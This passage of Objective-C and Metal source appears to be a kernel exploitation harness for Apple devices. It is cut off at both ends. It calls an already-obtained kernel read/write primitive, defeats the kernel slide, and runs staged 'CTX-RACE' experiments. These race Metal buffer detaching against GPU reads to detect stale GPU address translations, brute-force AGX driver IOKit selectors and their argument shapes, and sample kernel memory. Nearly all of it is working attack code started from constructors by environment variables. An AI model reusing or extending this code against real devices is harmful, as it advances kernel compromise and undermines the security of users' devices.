                    if (svc2) IOObjectRelease(svc2);
                    if (kr2 == KERN_SUCCESS) reopenOk++;
                    for (int s = 0; s < 32 && H; ++s) {
                        uint8_t b10[16] = {0}, b620[40] = {0};
                        if (krw_kreadbuf(H + 0x10, b10, 16) == 0) {
                            samples++;
                            if (b10[1]) fwHiDuring++;
                            if (b10[0]) H10nz++;
                            uint32_t act = *(uint32_t*)(b10 + 8);
                            if (act != 0xFFFFFFFFu) { if (act < actMin) actMin = act; if (act > actMax) actMax = act; }
                        }
                        (void)b620;
                    }
                    if (kr2 == KERN_SUCCESS) IOServiceClose(connA2);
                }
                hitTotal += fwHiDuring;
                PLog(@"delta=%7.0fus: closes=%d reopenOk=%llu Hsamples=%llu fwHi=%llu H10nz=%llu act[%u..%u] churn=%llu",
                     deltas_us[di], reps, reopenOk, samples, fwHiDuring, H10nz, actMin, actMax, gCRChurn);
                UATWriteReport(@"ctx_race.log");
            }

            gCRStop = 1;
            pthread_join(thChurn, NULL);
            IOServiceClose(connB);
            IOServiceClose(connC);
            PLog(@"CTX_RACE done hits=%llu (v1 = H-page + lifecycle telemetry; GPU stale oracle on connC = next rev)", hitTotal);
            UATWriteReport(@"ctx_race.log");
            if (bulk) krw_kread_bulk_session_end();
            exit(0);
        }
    });
}

__attribute__((constructor(103)))
static void CtxRaceCtor(void){ CtxRaceEntry(); }

// ============================================================================
// CTX-RACE v2 (2026-12-30): Metal detachBacking as the ep11 trigger surface.
// Rationale: v1 proved bare AGX connections never reach UAT mutation (H dead
// across 350 lifecycle rounds); detachBacking -> prepareFWUnmap is the verified
// path (morning A/B experiments). Compose our own primitives:
//   trigger  = [victim performSelector:detachBacking]  (warm'd, CPU map kept)
//   oracle   = GPU condwrite/read probe on orphan VA (S4 infra, verified)
//   witness  = KRW burst-sample of H page during the window
//   scan     = delta between detach and GPU probe, 7 log steps x 40 reps
// Launch with env CTX_RACE2=1.
// ============================================================================
#import <Metal/Metal.h>

static id<MTLDevice> gCR2Dev;
static id<MTLCommandQueue> gCR2Q;
static id<MTLComputePipelineState> gCR2ReadPSO;
static id<MTLComputePipelineState> gCR2CondPSO;
static id<MTLBuffer> gCR2Out;
static const NSUInteger kCR2N = 64;
static const int kCR2NVIC = 8;

static kern_return_t CR2GpuReadBuf(id<MTLBuffer> victim){
    memset(gCR2Out.contents,0,kCR2N*4);
    id<MTLCommandBuffer> cb=[gCR2Q commandBuffer];
    id<MTLComputeCommandEncoder> en=[cb computeCommandEncoder];
    [en setComputePipelineState:gCR2ReadPSO];
    [en setBuffer:victim offset:0 atIndex:0]; // direct bind: stays in residency tracking
    [en setBuffer:gCR2Out offset:0 atIndex:1];
    [en dispatchThreads:MTLSizeMake(kCR2N,1,1) threadsPerThreadgroup:MTLSizeMake(kCR2N,1,1)];
    [en endEncoding];[cb commit];[cb waitUntilCompleted];
    return (kern_return_t)cb.status; // 4=Completed
}

static void CtxRace2Entry(void)
{
    int argc = *_NSGetArgc(); char **argv = *_NSGetArgv();
    BOOL hit = NO;
    for (int i = 1; i < argc; ++i) if (strcmp(argv[i], "--ctx-race2") == 0) hit = YES;
    if (!hit && getenv("CTX_RACE2") != NULL) hit = YES;
    if (!hit) return;

    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        @autoreleasepool {
            PLog(@"CTX_RACE2 begin pid=%d", getpid());
            UATWriteReport(@"ctx_race2.log");
            EnsureKernelcache();
            int st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st == KRWStatusSlideStaged)
                st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st != KRWStatusOK) { PLog(@"krw_init FAIL (%d)", st); exit(1); }
            uint64_t slide = krw_info().kernelSlide;
            // v5: restore bulk session; Metal runs in a forked child so the
            // ANE bulk session cannot interfere with GPU work (v4 no-bulk hung in krw)
            BOOL sess = (krw_kread_bulk_session_begin() == 0);
            PLog(@"bulk session=%d", sess);
            uint64_t H = 0;
            krw_kreadbuf(kUAT_HGlobStatic + slide, &H, 8);
            uint64_t m0 = 0; if (H) krw_kreadbuf(H, &m0, 8);
            PLog(@"KRW ready slide=%#llx H=%#llx magic=%#llx (sess=%d)", slide, H, m0, sess);

            // fork: child = all Metal work; parent = wait (taskDied watch)
            pid_t kid = fork();
            if (kid > 0) {
                int ws = 0; waitpid(kid, &ws, 0);
                PLog(@"metal child exited status=%#x", ws);
                exit(0);
            }

            gCR2Dev = MTLCreateSystemDefaultDevice();
            if (!gCR2Dev) { PLog(@"no MTLDevice"); exit(2); }
            gCR2Q = [gCR2Dev newCommandQueue];
            NSError* err = nil;
            NSString* rs = @"#include <metal_stdlib>\nusing namespace metal;\n"
              "struct A{device const uint* p;};\n"
              "kernel void rd(device A& a[[buffer(0)]],device uint* o[[buffer(1)]],uint g[[thread_position_in_grid]]){o[g]=a.p[g];}\n";
            id<MTLLibrary> rl = [gCR2Dev newLibraryWithSource:rs options:nil error:&err];
            gCR2ReadPSO = [gCR2Dev newComputePipelineStateWithFunction:[rl newFunctionWithName:@"rd"] error:&err];
            NSString* cs = @"#include <metal_stdlib>\nusing namespace metal;\n"
              "struct C{device const uint* p; ulong maskexpect;};\n"
              "kernel void cw(device C& a[[buffer(0)]],device uint* o[[buffer(1)]],uint g[[thread_position_in_grid]]){\n"
              "  uint v=a.p[g]; uint mask=(uint)(a.maskexpect & 0xffffffffu); uint expect=(uint)(a.maskexpect>>32);\n"
              "  o[g]=((v & mask)==expect) ? 1u : 0u; }\n";
            id<MTLLibrary> cl = [gCR2Dev newLibraryWithSource:cs options:nil error:&err];
            gCR2CondPSO = [gCR2Dev newComputePipelineStateWithFunction:[cl newFunctionWithName:@"cw"] error:&err];
            gCR2Out = [gCR2Dev newBufferWithLength:kCR2N*4 options:MTLResourceStorageModeShared];
            if (!gCR2ReadPSO || !gCR2CondPSO) { PLog(@"pso fail"); exit(2); }
            PLog(@"shaders ready");

            // victims: 8 x 256KB noCopy mmap, magic CA|pg<<8|q
            const uint32_t CA = 0x11110000u;
            id<MTLBuffer> vics[kCR2NVIC]; MTLGPUAddress vGs[kCR2NVIC]; void* mems[kCR2NVIC];
            SEL dbs = NSSelectorFromString(@"detachBacking");
            for (int i = 0; i < kCR2NVIC; ++i) {
                mems[i] = mmap(NULL, 256*1024, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANON, -1, 0);
                for (int pg = 0; pg < 16; ++pg) for (NSUInteger q = 0; q < kCR2N; ++q)
                    ((uint32_t*)((uint8_t*)mems[i] + pg*16384))[q] = CA | ((uint32_t)pg << 8) | (q & 0xff);
                vics[i] = [gCR2Dev newBufferWithBytesNoCopy:mems[i] length:256*1024
                    options:MTLResourceStorageModeShared deallocator:^(void*, size_t){}];
                vGs[i] = [vics[i] gpuAddress];
                CR2GpuReadBuf(vics[i]);   // warm: GPU-resident
            }
            { kern_return_t st0 = CR2GpuReadBuf(vics[0]);
              uint32_t* op = (uint32_t*)gCR2Out.contents;
              int m = 0; for (NSUInteger q = 0; q < kCR2N; ++q) if (op[q] == (CA|q)) m++;
              PLog(@"pre-detach probe status=%d magic=%d/%lu", st0, m, (unsigned long)kCR2N); }

            SEL selChurn = NULL; // (sel6/7 churn not needed here; detach drives UAT)
            (void)selChurn;

            double deltas_us[] = {0, 100, 300, 1000, 3000, 10000, 30000};
            int reps = 40, nd = 7;
            for (int di = 0; di < nd; ++di) {
                uint64_t magicTot = 0, zeroTot = 0, errTot = 0, fwHiWin = 0, Hs = 0, staleOther = 0;
                for (int r = 0; r < reps; ++r) {
                    for (int i = 0; i < kCR2NVIC; ++i) [vics[i] performSelector:dbs];  // ep11 path
                    // KRW H-page burst sampling during the first ~3ms of the window
                    for (int s = 0; s < 24 && H; ++s) {
                        uint8_t b10[16] = {0};
                        if (krw_kreadbuf(H + 0x10, b10, 16) == 0) { Hs++; if (b10[1]) fwHiWin++; }
                    }
                    if (deltas_us[di] > 0) usleep((useconds_t)deltas_us[di]);
                    kern_return_t pr = CR2GpuReadBuf(vics[0]);
                    uint32_t* op = (uint32_t*)gCR2Out.contents;
                    int mg = 0, zr = 0, oth = 0;
                    for (NSUInteger q = 0; q < kCR2N; ++q) {
                        uint32_t v = op[q];
                        if (v == (CA|q)) mg++;
                        else if (v == 0) zr++;
                        else oth++;
                    }
                    magicTot += mg; zeroTot += zr; staleOther += oth;
                    if (pr != 1) errTot++;
                    // re-warm for next round: CPU maps kept, re-bind backing
                    for (int i = 0; i < kCR2NVIC; ++i) CR2GpuReadBuf(vics[i]);
                }
                PLog(@"d=%7.0fus: reps=%d magic=%llu zero=%llu other=%llu err=%llu | Hs=%llu fwHi=%llu",
                     deltas_us[di], reps, magicTot, zeroTot, staleOther, errTot, Hs, fwHiWin);
                UATWriteReport(@"ctx_race2.log");
            }
            PLog(@"CTX_RACE2 done (magic>0 while zero=0 => stale translation alive; other!=0 => stale content)");
            UATWriteReport(@"ctx_race2.log");
            exit(0);
        }
    });
}

__attribute__((constructor(104)))
static void CtxRace2Ctor(void){ CtxRace2Entry(); }


// ============================================================================
// CTX-RACE3: selector-61 mux trigger (route A, pure userland)
//   sel61 -> AGX mux 0xae28358 -> set/removeClientContextID -> ep10/ep11
//   Observes H page (handoff region) + TTBAT slot before/after each round.
//   Launch with env CTX_RACE3=1.
// ============================================================================
static void CtxRace3Entry(void)
{
    int argc = *_NSGetArgc(); char **argv = *_NSGetArgv();
    BOOL hit = NO;
    for (int i = 1; i < argc; ++i) if (strcmp(argv[i], "--ctx-race3") == 0) hit = YES;
    if (!hit && getenv("CTX_RACE3") != NULL) hit = YES;
    if (!hit) return;

    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        @autoreleasepool {
            PLog(@"CTX_RACE3 begin pid=%d", getpid());
            UATWriteReport(@"ctx_race3.log");
            EnsureKernelcache();
            int st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st == KRWStatusSlideStaged)
                st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st != KRWStatusOK) { PLog(@"krw_init FAIL (%d)", st); exit(1); }
            uint64_t slide = krw_info().kernelSlide;
            BOOL sess = (krw_kread_bulk_session_begin() == 0);
            uint64_t H = 0;
            krw_kreadbuf(kUAT_HGlobStatic + slide, &H, 8);
            PLog(@"KRW ready slide=%#llx H=%#llx sess=%d", slide, H, sess);

            io_service_t svc = IOServiceGetMatchingService(kIOMainPortDefault,
                IOServiceMatching("AGXAccelerator"));
            if (!svc) { PLog(@"no AGX service"); exit(2); }
            io_connect_t conn = 0;
            kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 1, &conn);
            PLog(@"IOServiceOpen ct=1 kr=0x%x conn=%u", kr, conn);
            if (kr != 0 || !conn) exit(2);

            // baseline H sample
            uint64_t baseline[8] = {0};
            if (H) for (int s = 0; s < 8; ++s)
                krw_kreadbuf(H + (uint64_t)s*8, &baseline[s], 8);
            PLog(@"H baseline: %016llx %016llx %016llx %016llx",
                 baseline[0], baseline[1], baseline[2], baseline[3]);
            PLog(@"H baseline2: %016llx %016llx %016llx %016llx",
                 baseline[4], baseline[5], baseline[6], baseline[7]);

            // selector 61 probe: scalar in = 0, structure = 0 (dispatch counts=1 checkScalarInputCount?)
            // counts field 0x4000100000001: likely checkScalarInputCount=0/1 — try bare call first
            uint64_t inScalars[8] = {0};
            uint64_t outScalars[8] = {0};
            uint32_t outCnt = 8;
            uint8_t inStruct[0x40]; memset(inStruct, 0, sizeof(inStruct));
            uint8_t outStruct[0x40]; uint32_t outStructSz = sizeof(outStruct);
            kr = IOConnectCallMethod(conn, 61,
                inScalars, 0, NULL, 0,
                outScalars, &outCnt, outStruct, &outStructSz);
            PLog(@"sel61 bare kr=0x%x outCnt=%u outStructSz=%u", kr, outCnt, outStructSz);

            // immediate H sample
            uint64_t after[8] = {0};
            if (H) for (int s = 0; s < 8; ++s)
                krw_kreadbuf(H + (uint64_t)s*8, &after[s], 8);
            PLog(@"H after sel61: %016llx %016llx %016llx %016llx",
                 after[0], after[1], after[2], after[3]);

            // scan deltas vs baseline
            int changed = 0;
            for (int s = 0; s < 8; ++s)
                if (baseline[s] != after[s]) changed++;
            PLog(@"H changed words: %d/8", changed);

            // multi-round churn: 20 rounds sel61, sample H activeCtx each round
            uint64_t activeCtxPrev = 0;
            for (int r = 0; r < 20; ++r) {
                outCnt = 8; outStructSz = sizeof(outStruct);
                kr = IOConnectCallMethod(conn, 61,
                    inScalars, 0, NULL, 0,
                    outScalars, &outCnt, outStruct, &outStructSz);
                if (kr != 0) { PLog(@"round %d sel61 kr=0x%x", r, kr); break; }
                uint64_t act = 0;
                if (H) krw_kreadbuf(H + 0x18, &act, 8);  // activeCtx offset guess
                if (r == 0) activeCtxPrev = act;
                if (act != activeCtxPrev) {
                    PLog(@"round %d H+0x18 changed: %#llx -> %#llx", r, activeCtxPrev, act);
                    activeCtxPrev = act;
                }
                usleep(2000);
            }
            PLog(@"CTX_RACE3 done");
            UATWriteReport(@"ctx_race3.log");
            exit(0);
        }
    });
}

__attribute__((constructor(105)))
static void CtxRace3Ctor(void){ CtxRace3Entry(); }


// ============================================================================
// CTX-RACE4: empirical IOGPU user-client / selector enumeration
//   Rationale: static dispatch-table hunting is expensive; the device answers
//   directly. Phase 1 discovers which service+clientType opens, Phase 2 probes
//   selectors with NULL args (IOKit validates sizes before acting -> safe),
//   Phase 3 samples the H page around any selector that is NOT unsupported.
//   Launch with env CTX_RACE4=1.
// ============================================================================
static void CtxRace4Entry(void)
{
    int argc = *_NSGetArgc(); char **argv = *_NSGetArgv();
    BOOL hit = NO;
    for (int i = 1; i < argc; ++i) if (strcmp(argv[i], "--ctx-race4") == 0) hit = YES;
    if (!hit && getenv("CTX_RACE4") != NULL) hit = YES;
    if (!hit) return;

    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        @autoreleasepool {
            PLog(@"CTX_RACE4 begin pid=%d", getpid());
            UATWriteReport(@"ctx_race4.log");
            EnsureKernelcache();
            int st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st == KRWStatusSlideStaged)
                st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st != KRWStatusOK) { PLog(@"krw_init FAIL (%d)", st); exit(1); }
            uint64_t slide = krw_info().kernelSlide;
            BOOL sess = (krw_kread_bulk_session_begin() == 0);
            uint64_t H = 0;
            krw_kreadbuf(kUAT_HGlobStatic + slide, &H, 8);
            PLog(@"KRW ready slide=%#llx H=%#llx sess=%d", slide, H, sess);

            uint64_t hBase[8] = {0};
            if (H) for (int s = 0; s < 8; ++s) krw_kreadbuf(H + (uint64_t)s*8, &hBase[s], 8);
            PLog(@"H base: %016llx %016llx %016llx %016llx", hBase[0],hBase[1],hBase[2],hBase[3]);

            // ---- Phase 1: which service names exist, which clientTypes open ----
            const char *names[] = {"IOGPUDevice","AGXAccelerator","AGXAcceleratorG18P",
                                   "IOGPU","AGXDeviceUserClient","IOGPUFamily"};
            io_service_t foundSvc = 0; const char *foundName = NULL;
            for (int n = 0; n < 6; ++n) {
                io_service_t s = IOServiceGetMatchingService(kIOMainPortDefault,
                    IOServiceMatching(names[n]));
                PLog(@"svc %-22s -> %s", names[n], s ? "FOUND" : "none");
                if (s && !foundSvc) { foundSvc = s; foundName = names[n]; }
                else if (s) IOObjectRelease(s);
            }
            if (!foundSvc) { PLog(@"no GPU service at all"); exit(2); }

            io_connect_t conn = 0; int goodType = -1;
            for (int ct = 0; ct <= 4; ++ct) {
                io_connect_t c = 0;
                kern_return_t kr = IOServiceOpen(foundSvc, mach_task_self(), ct, &c);
                PLog(@"open %s ct=%d kr=0x%x conn=%u", foundName, ct, kr, c);
                if (kr == 0 && c) {
                    if (goodType < 0) { conn = c; goodType = ct; }
                    else IOServiceClose(c);
                }
            }
            if (goodType < 0) { PLog(@"no clientType opened"); exit(2); }
            PLog(@"using %s ct=%d conn=%u", foundName, goodType, conn);

            // ---- Phase 2: selector enumeration, NULL args (size validation first) ----
            // 0xe00002bf = unsupported, 0xe00002c2 = badArgument, 0 = success
            int nUnsupported = 0, nBadArg = 0, nOk = 0, nOther = 0;
            uint32_t interesting[64]; int nInteresting = 0;
            for (uint32_t sel = 0; sel < 0x60; ++sel) {
                uint64_t outS[8] = {0}; uint32_t outCnt = 8;
                kern_return_t kr = IOConnectCallMethod(conn, sel,
                    NULL, 0, NULL, 0, outS, &outCnt, NULL, NULL);
                // 0xe00002c7 = kIOReturnUnsupported (no such selector)
                // 0xe00002c2 = kIOReturnBadArgument, 0xe00002bf = kIOReturnIPCError
                if (kr == 0) { nOk++; PLog(@"sel %3u OK outCnt=%u out0=%#llx", sel, outCnt, outS[0]); }
                else if (kr == 0xe00002c7) { nUnsupported++; }
                else if (kr == 0xe00002c2) { nBadArg++; PLog(@"sel %3u badArg (EXISTS, needs struct)", sel); }
                else { nOther++; PLog(@"sel %3u kr=0x%x", sel, kr); }

                if (kr != 0xe00002c7 && nInteresting < 64) interesting[nInteresting++] = sel;

                // H page delta check after every selector that EXISTS
                if (kr != 0xe00002c7 && H) {
                    uint64_t now[8] = {0};
                    for (int s = 0; s < 8; ++s) krw_kreadbuf(H + (uint64_t)s*8, &now[s], 8);
                    int ch = 0;
                    for (int s = 0; s < 8; ++s) if (now[s] != hBase[s]) ch++;
                    if (ch) {
                        PLog(@"  ** H changed after sel %u: %d/8 words", sel, ch);
                        PLog(@"     now: %016llx %016llx %016llx %016llx", now[0],now[1],now[2],now[3]);
                        for (int s = 0; s < 8; ++s) hBase[s] = now[s];
                    }
                }
            }
            PLog(@"selector census: ok=%d badArg=%d unsupported=%d other=%d",
                 nOk, nBadArg, nUnsupported, nOther);
            NSMutableString *is = [NSMutableString string];
            for (int i = 0; i < nInteresting; ++i) [is appendFormat:@"%u ", interesting[i]];
            PLog(@"non-unsupported selectors: %@", is);

            PLog(@"CTX_RACE4 done");
            UATWriteReport(@"ctx_race4.log");
            exit(0);
        }
    });
}

__attribute__((constructor(106)))
static void CtxRace4Ctor(void){ CtxRace4Entry(); }


// ============================================================================
// CTX-RACE5: ABI discovery for the 56 live AGX selectors (race4 census)
//   race4 proved sel 0..55 EXIST (badArgument = size check, not unsupported).
//   Here we find each selector's accepted argument shape with ZEROED buffers
//   (safest: zeroed args mostly fail closed), then watch the H page for any
//   selector that actually executes. Known anchors: sel6 struct=0x410, sel7
//   scalar=1 (from v1). Output = ABI table for targeted remove/set hunting.
//   Launch with env CTX_RACE5=1.
// ============================================================================
static void CtxRace5Entry(void)
{
    int argc = *_NSGetArgc(); char **argv = *_NSGetArgv();
    BOOL hit = NO;
    for (int i = 1; i < argc; ++i) if (strcmp(argv[i], "--ctx-race5") == 0) hit = YES;
    if (!hit && getenv("CTX_RACE5") != NULL) hit = YES;
    if (!hit) return;

    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        @autoreleasepool {
            PLog(@"CTX_RACE5 begin pid=%d", getpid());
            UATWriteReport(@"ctx_race5.log");
            EnsureKernelcache();
            int st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st == KRWStatusSlideStaged)
                st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st != KRWStatusOK) { PLog(@"krw_init FAIL (%d)", st); exit(1); }
            uint64_t slide = krw_info().kernelSlide;
            BOOL sess = (krw_kread_bulk_session_begin() == 0);
            uint64_t H = 0;
            krw_kreadbuf(kUAT_HGlobStatic + slide, &H, 8);
            PLog(@"KRW ready slide=%#llx H=%#llx sess=%d", slide, H, sess);

            io_service_t svc = IOServiceGetMatchingService(kIOMainPortDefault,
                IOServiceMatching("AGXAccelerator"));
            io_connect_t conn = 0;
            kern_return_t kr0 = IOServiceOpen(svc, mach_task_self(), 1, &conn);
            if (kr0 != 0 || !conn) { PLog(@"open fail 0x%x", kr0); exit(2); }
            PLog(@"conn=%u", conn);

            uint64_t hBase[8] = {0};
            if (H) for (int s = 0; s < 8; ++s) krw_kreadbuf(H + (uint64_t)s*8, &hBase[s], 8);

            uint8_t inBuf[0x800]; memset(inBuf, 0, sizeof(inBuf));
            uint8_t outBuf[0x800];
            uint64_t inS[8]; uint64_t outS[8];

            // ---- Phase A: scalar-count scan (struct=0) ----
            PLog(@"--- phase A: scalar counts 0..8, struct=0 ---");
            int shapeFound[56]; for (int i=0;i<56;++i) shapeFound[i]=-1;
            for (uint32_t sel = 0; sel < 56; ++sel) {
                for (uint32_t nc = 0; nc <= 8; ++nc) {
                    memset(inS, 0, sizeof(inS));
                    uint32_t outSz = 0;
                    kern_return_t kr = IOConnectCallMethod(conn, sel,
                        inS, nc, NULL, 0, NULL, NULL, NULL, &outSz);
                    // 0x2c2=badArgument AND 0x2bf=IPCError are BOTH size rejections.
                    // Only kr==0 (or a driver-side error) means the method executed.
                    if (kr != 0xe00002c2 && kr != 0xe00002bf) {
                        PLog(@"sel %2u scalars=%u -> kr=0x%x", sel, nc, kr);
                        shapeFound[sel] = (int)nc;
                        break;
                    }
                }
            }

            // ---- Phase B: struct-size scan for those still badArg at all scalar counts ----
            PLog(@"--- phase B: struct sizes, scalars=0 ---");
            const uint32_t sizes[] = {8,0x10,0x18,0x20,0x28,0x30,0x38,0x40,0x48,0x60,0x80,0x100,0x180,0x200,0x300,0x410,0x600};
            for (uint32_t sel = 0; sel < 56; ++sel) {
                if (shapeFound[sel] >= 0) continue;
                for (int si = 0; si < 17; ++si) {
                    uint32_t sz = sizes[si];
                    memset(inBuf, 0, sz); memset(outBuf, 0, sizeof(outBuf));
                    // v1-proven shape: NO scalar output (NULL,NULL), struct out = 16B.
                    // Passing outCnt=8 caused IPCError on every selector.
                    uint32_t outSz = 16;
                    kern_return_t kr = IOConnectCallMethod(conn, sel,
                        NULL, 0, inBuf, sz, NULL, NULL, outBuf, &outSz);
                    if (kr != 0xe00002c2 && kr != 0xe00002bf) {
                        PLog(@"sel %2u struct=%#x -> kr=0x%x outSz=%#x out0=%#llx", sel, sz, kr, outSz, *(uint64_t*)outBuf);
                        shapeFound[sel] = 1000 + (int)sz;
                        break;
                    }
                }
            }

            // ---- summary + H watch ----
            int nShape = 0;
            NSMutableString *tbl = [NSMutableString string];
            for (uint32_t sel = 0; sel < 56; ++sel) {
                if (shapeFound[sel] >= 0) {
                    nShape++;
                    if (shapeFound[sel] >= 1000)
                        [tbl appendFormat:@"%u:struct%#x ", sel, shapeFound[sel]-1000];
                    else
                        [tbl appendFormat:@"%u:scalar%d ", sel, shapeFound[sel]];
                }
            }
            PLog(@"ABI shapes found: %d/56", nShape);
            PLog(@"ABI table: %@", tbl);

            if (H) {
                uint64_t now[8] = {0};
                for (int s = 0; s < 8; ++s) krw_kreadbuf(H + (uint64_t)s*8, &now[s], 8);
                int ch = 0; for (int s = 0; s < 8; ++s) if (now[s]!=hBase[s]) ch++;
                PLog(@"H delta after full ABI scan: %d/8 words", ch);
                PLog(@"H now: %016llx %016llx %016llx %016llx", now[0],now[1],now[2],now[3]);
                PLog(@"H now2: %016llx %016llx %016llx %016llx", now[4],now[5],now[6],now[7]);
            }
            PLog(@"CTX_RACE5 done");
            UATWriteReport(@"ctx_race5.log");
            exit(0);
        }
    });
}

__attribute__((constructor(107)))
static void CtxRace5Ctor(void){ CtxRace5Entry(); }


// ============================================================================
// CTX-RACE6: checkpointed ABI scan (race5 died mid-scan after sel41 kr=0)
//   Adds: (1) positive control sel6/struct0x410 must return 0 before scanning,
//   (2) per-call checkpoint flushed to disk so a crash pinpoints the selector,
//   (3) CTX_RACE6_SKIP="n,n" to skip known-killer selectors,
//   (4) H-page sample after every selector that actually executes.
//   Launch with env CTX_RACE6=1.
// ============================================================================
static void CR6Checkpoint(NSString *s){
    NSString *p = [NSString stringWithFormat:@"%@/Documents/cr6_checkpoint.txt",
                   NSHomeDirectory()];
    [s writeToFile:p atomically:YES encoding:NSUTF8StringEncoding error:nil];
}
static void CtxRace6Entry(void)
{
    int argc = *_NSGetArgc(); char **argv = *_NSGetArgv();
    BOOL hit = NO;
    for (int i = 1; i < argc; ++i) if (strcmp(argv[i], "--ctx-race6") == 0) hit = YES;
    if (!hit && getenv("CTX_RACE6") != NULL) hit = YES;
    if (!hit) return;

    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        @autoreleasepool {
            PLog(@"CTX_RACE6 begin pid=%d", getpid());
            UATWriteReport(@"ctx_race6.log");
            EnsureKernelcache();
            int st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st == KRWStatusSlideStaged)
                st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st != KRWStatusOK) { PLog(@"krw_init FAIL (%d)", st); exit(1); }
            uint64_t slide = krw_info().kernelSlide;
            BOOL sess = (krw_kread_bulk_session_begin() == 0);
            uint64_t H = 0;
            krw_kreadbuf(kUAT_HGlobStatic + slide, &H, 8);
            PLog(@"KRW ready slide=%#llx H=%#llx sess=%d", slide, H, sess);

            io_service_t svc = IOServiceGetMatchingService(kIOMainPortDefault,
                IOServiceMatching("AGXAccelerator"));
            io_connect_t conn = 0;
            if (IOServiceOpen(svc, mach_task_self(), 1, &conn) != 0 || !conn) {
                PLog(@"open fail"); exit(2);
            }

            // ---- positive control: v1-proven sel6 must succeed ----
            { uint8_t qIn[0x410]; uint8_t qOut[16];
              memset(qIn,0,sizeof qIn); memset(qOut,0,sizeof qOut);
              uint32_t osz = 16;
              kern_return_t kc = IOConnectCallMethod(conn,6,NULL,0,qIn,0x410,NULL,NULL,qOut,&osz);
              PLog(@"POSITIVE CONTROL sel6 struct0x410 kr=0x%x qid=%#llx", kc, *(uint64_t*)qOut);
              UATWriteReport(@"ctx_race6.log");
              if (kc != 0) { PLog(@"control FAILED - aborting, call shape wrong"); exit(3); }
              uint64_t qid = *(uint64_t*)qOut;
              IOConnectCallMethod(conn,7,&qid,1,NULL,0,NULL,NULL,NULL,NULL);
            }

            // skip list
            int skip[56]; for (int i=0;i<56;++i) skip[i]=0;
            const char *sk = getenv("CTX_RACE6_SKIP");
            if (sk) { NSString *s=[NSString stringWithUTF8String:sk];
                for (NSString *t in [s componentsSeparatedByString:@","]) {
                    int v=[t intValue]; if (v>=0&&v<56) { skip[v]=1; PLog(@"skip sel %d", v); } } }

            uint64_t hBase[8]={0};
            if (H) for (int s=0;s<8;++s) krw_kreadbuf(H+(uint64_t)s*8,&hBase[s],8);

            uint8_t inBuf[0x800]; uint8_t outBuf[16]; uint64_t inS[8];
            const uint32_t sizes[]={8,0x10,0x18,0x20,0x28,0x30,0x38,0x40,0x48,0x60,0x80,0x100,0x180,0x200,0x300,0x410,0x600};
            int nExec=0;
            NSMutableString *exec=[NSMutableString string];

            for (uint32_t sel=0; sel<56; ++sel) {
                if (skip[sel]) continue;
                BOOL done=NO;
                // scalar shapes first
                for (uint32_t nc=0; nc<=4 && !done; ++nc) {
                    CR6Checkpoint([NSString stringWithFormat:@"sel %u scalars %u", sel, nc]);
                    memset(inS,0,sizeof inS);
                    uint32_t osz=0;
                    kern_return_t kr=IOConnectCallMethod(conn,sel,inS,nc,NULL,0,NULL,NULL,NULL,&osz);
                    if (kr!=0xe00002c2 && kr!=0xe00002bf && kr!=0xe00002c7) {
                        PLog(@"EXEC sel %2u scalars=%u kr=0x%x", sel, nc, kr);
                        [exec appendFormat:@"%u:s%u(0x%x) ",sel,nc,kr];
                        nExec++; done=YES;
                    }
                }
                // struct shapes
                for (int si=0; si<17 && !done; ++si) {
                    uint32_t sz=sizes[si];
                    CR6Checkpoint([NSString stringWithFormat:@"sel %u struct %#x", sel, sz]);
                    memset(inBuf,0,sz); memset(outBuf,0,sizeof outBuf);
                    uint32_t osz=16;
                    kern_return_t kr=IOConnectCallMethod(conn,sel,NULL,0,inBuf,sz,NULL,NULL,outBuf,&osz);
                    if (kr!=0xe00002c2 && kr!=0xe00002bf && kr!=0xe00002c7) {
                        PLog(@"EXEC sel %2u struct=%#x kr=0x%x out0=%#llx", sel, sz, kr, *(uint64_t*)outBuf);
                        [exec appendFormat:@"%u:st%#x(0x%x) ",sel,sz,kr];
                        nExec++; done=YES;
                    }
                }
                if (done && H) {
                    uint64_t now[8]={0};
                    for (int s=0;s<8;++s) krw_kreadbuf(H+(uint64_t)s*8,&now[s],8);
                    int ch=0; for (int s=0;s<8;++s) if (now[s]!=hBase[s]) ch++;
                    if (ch) {
                        PLog(@"  ** H CHANGED after sel %u: %d/8", sel, ch);
                        PLog(@"     %016llx %016llx %016llx %016llx", now[0],now[1],now[2],now[3]);
                        for (int s=0;s<8;++s) hBase[s]=now[s];
                    }
                    UATWriteReport(@"ctx_race6.log");
                }
            }
            CR6Checkpoint(@"completed");
            PLog(@"executed selectors: %d", nExec);
            PLog(@"exec table: %@", exec);
            PLog(@"CTX_RACE6 done");
            UATWriteReport(@"ctx_race6.log");
            exit(0);
        }
    });
}

__attribute__((constructor(108)))
static void CtxRace6Ctor(void){ CtxRace6Entry(); }


// ============================================================================
// CTX-RACE7: observe H page under REAL GPU work (no more empty-queue churn)
//   race6 showed activeCtx stayed 0xFFFF the whole time = no UAT ctx ever
//   allocated. So: allocate real Metal work, sample H, release, sample again.
//   Full H dump (0x200 bytes) at each stage, not just 8 words.
//   Launch with env CTX_RACE7=1.
// ============================================================================
static void CR7DumpH(uint64_t H, const char *tag){
    if (!H) { PLog(@"%s: H=0", tag); return; }
    uint64_t w[64]; memset(w,0,sizeof w);
    for (int i=0;i<64;++i) krw_kreadbuf(H+(uint64_t)i*8,&w[i],8);
    PLog(@"--- H dump %s ---", tag);
    for (int r=0;r<8;++r)
        PLog(@"  +%03x: %016llx %016llx %016llx %016llx",
